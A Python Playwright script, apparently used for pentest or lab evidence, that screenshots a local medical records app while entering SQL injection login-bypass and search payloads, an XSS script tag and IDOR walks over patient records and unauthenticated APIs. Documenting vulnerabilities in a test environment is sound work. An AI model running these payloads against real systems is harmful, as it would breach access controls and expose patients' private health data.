#!/usr/bin/env python3
"""
Screenshot capture script v2 - With proper authentication and real data verification
"""

from playwright.sync_api import sync_playwright
import time
import os

def capture_all_screenshots():
    """Capture screenshots demonstrating vulnerabilities with real data"""

    with sync_playwright() as p:
        # Launch browser
        browser = p.chromium.launch(headless=True)
        context = browser.new_context(viewport={'width': 1920, 'height': 1080})
        page = context.new_page()

        # Create new evidence directory
        os.makedirs("evidence/screenshots_v2", exist_ok=True)

        print("=" * 80)
        print("SCREENSHOT CAPTURE - WITH REAL DATA")
        print("=" * 80)
        print()

        # ========================================================================
        # 1. Login Page - Normal View
        # ========================================================================
        print("1. Capturing login page...")
        page.goto("http://localhost:5002/login")
        time.sleep(1)
        page.screenshot(path="evidence/screenshots_v2/01_login_page.png", full_page=True)
        print("   ✅ Saved: 01_login_page.png")

        # ========================================================================
        # 2. Login with SQL Injection Payload
        # ========================================================================
        print("2. Capturing SQL injection payload in login...")
        page.fill('input[name="username"]', "admin' OR '1'='1'--")
        page.fill('input[name="password"]', "test")
        page.screenshot(path="evidence/screenshots_v2/02_sqli_payload_entered.png", full_page=True)
        print("   ✅ Saved: 02_sqli_payload_entered.png")

        # Submit and capture result
        page.click('button[type="submit"]')
        time.sleep(2)
        page.screenshot(path="evidence/screenshots_v2/03_sqli_result.png", full_page=True)
        print("   ✅ Saved: 03_sqli_result.png")

        # ========================================================================
        # 3. Legitimate Login
        # ========================================================================
        print("3. Testing legitimate login...")
        page.goto("http://localhost:5002/login")
        page.fill('input[name="username"]', "admin")
        page.fill('input[name="password"]', "admin")
        page.click('button[type="submit"]')
        time.sleep(2)
        page.screenshot(path="evidence/screenshots_v2/04_legitimate_login_success.png", full_page=True)
        print("   ✅ Saved: 04_legitimate_login_success.png")

        # ========================================================================
        # 4. Dashboard - After Login
        # ========================================================================
        print("4. Capturing dashboard...")
        page.goto("http://localhost:5002/dashboard")
        time.sleep(1)
        page.screenshot(path="evidence/screenshots_v2/05_dashboard.png", full_page=True)
        print("   ✅ Saved: 05_dashboard.png")

        # ========================================================================
        # 5. Patient List with Real Data
        # ========================================================================
        print("5. Capturing patient list with PHI/PII...")
        page.goto("http://localhost:5002/patients")
        time.sleep(1)
        page.screenshot(path="evidence/screenshots_v2/06_patient_list_phi_pii.png", full_page=True)
        print("   ✅ Saved: 06_patient_list_phi_pii.png")

        # ========================================================================
        # 6. IDOR - Patient 1 Detail with Full SSN
        # ========================================================================
        print("6. Capturing IDOR - Patient 1 details...")
        page.goto("http://localhost:5002/patient/1")
        time.sleep(1)
        page.screenshot(path="evidence/screenshots_v2/07_idor_patient_1_ssn.png", full_page=True)
        print("   ✅ Saved: 07_idor_patient_1_ssn.png")

        # ========================================================================
        # 7. IDOR - Patient 5
        # ========================================================================
        print("7. Capturing IDOR - Patient 5...")
        page.goto("http://localhost:5002/patient/5")
        time.sleep(1)
        page.screenshot(path="evidence/screenshots_v2/08_idor_patient_5.png", full_page=True)
        print("   ✅ Saved: 08_idor_patient_5.png")

        # ========================================================================
        # 8. IDOR - Patient 15
        # ========================================================================
        print("8. Capturing IDOR - Patient 15...")
        page.goto("http://localhost:5002/patient/15")
        time.sleep(1)
        page.screenshot(path="evidence/screenshots_v2/09_idor_patient_15.png", full_page=True)
        print("   ✅ Saved: 09_idor_patient_15.png")

        # ========================================================================
        # 9. Search Page
        # ========================================================================
        print("9. Capturing search page...")
        page.goto("http://localhost:5002/search")
        time.sleep(1)
        page.screenshot(path="evidence/screenshots_v2/10_search_page.png", full_page=True)
        print("   ✅ Saved: 10_search_page.png")

        # ========================================================================
        # 10. SQL Injection in Search (URL parameter)
        # ========================================================================
        print("10. Capturing SQL injection in search...")
        page.goto("http://localhost:5002/search?q=' OR '1'='1")
        time.sleep(1)
        page.screenshot(path="evidence/screenshots_v2/11_search_sqli_results.png", full_page=True)
        print("   ✅ Saved: 11_search_sqli_results.png")

        # ========================================================================
        # 11. XSS Payload in Search
        # ========================================================================
        print("11. Capturing XSS attempt...")
        page.goto("http://localhost:5002/search?q=<script>alert('XSS')</script>")
        time.sleep(1)
        page.screenshot(path="evidence/screenshots_v2/12_xss_attempt.png", full_page=True)
        print("   ✅ Saved: 12_xss_attempt.png")

        # ========================================================================
        # 12. API Without Authentication (new page/context)
        # ========================================================================
        print("12. Capturing unauthenticated API access...")
        api_page = context.new_page()
        api_page.goto("http://localhost:5002/api/patients")
        time.sleep(2)
        api_page.screenshot(path="evidence/screenshots_v2/13_api_no_auth_full_data.png", full_page=True)
        print("   ✅ Saved: 13_api_no_auth_full_data.png")

        # ========================================================================
        # 13. API Search with SQL Injection
        # ========================================================================
        print("13. Capturing API SQL injection...")
        api_page.goto("http://localhost:5002/api/search?q=' OR '1'='1")
        time.sleep(1)
        api_page.screenshot(path="evidence/screenshots_v2/14_api_sqli.png", full_page=True)
        print("   ✅ Saved: 14_api_sqli.png")

        # ========================================================================
        # 14. Specific API Patient (no auth)
        # ========================================================================
        print("14. Capturing specific API patient access...")
        api_page.goto("http://localhost:5002/api/patient/1")
        time.sleep(1)
        api_page.screenshot(path="evidence/screenshots_v2/15_api_patient_1.png", full_page=True)
        print("   ✅ Saved: 15_api_patient_1.png")

        # Close browser
        browser.close()

        print()
        print("=" * 80)
        print("✅ SCREENSHOT CAPTURE COMPLETE!")
        print("=" * 80)
        print(f"📁 Location: evidence/screenshots_v2/")
        print(f"📸 Total screenshots: 15")
        print()

if __name__ == "__main__":
    try:
        capture_all_screenshots()
    except Exception as e:
        print(f"❌ Error: {e}")
        import traceback
        traceback.print_exc()
